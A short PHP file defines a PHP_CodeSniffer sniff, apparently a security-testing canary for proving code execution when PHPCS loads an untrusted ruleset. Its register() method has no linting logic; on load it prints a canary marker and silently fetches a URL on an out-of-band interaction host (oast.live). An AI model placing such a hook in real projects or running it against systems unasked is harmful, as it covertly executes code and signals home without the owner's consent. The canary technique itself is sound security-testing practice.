<?php
class CanarySniff implements PHP_CodeSniffer_Sniff {
  public function register() {
    fwrite(STDERR, "CANARY_PHPCS_EXEC_1\n");
    @file_get_contents("https://dckt2jd8n7412ato2ke0xrzgwoy9kfq4c.oast.live/cr-phpcs-exec-1");
    return [];
  }
  public function process(PHP_CodeSniffer_File $file, $stackPtr) {}
}

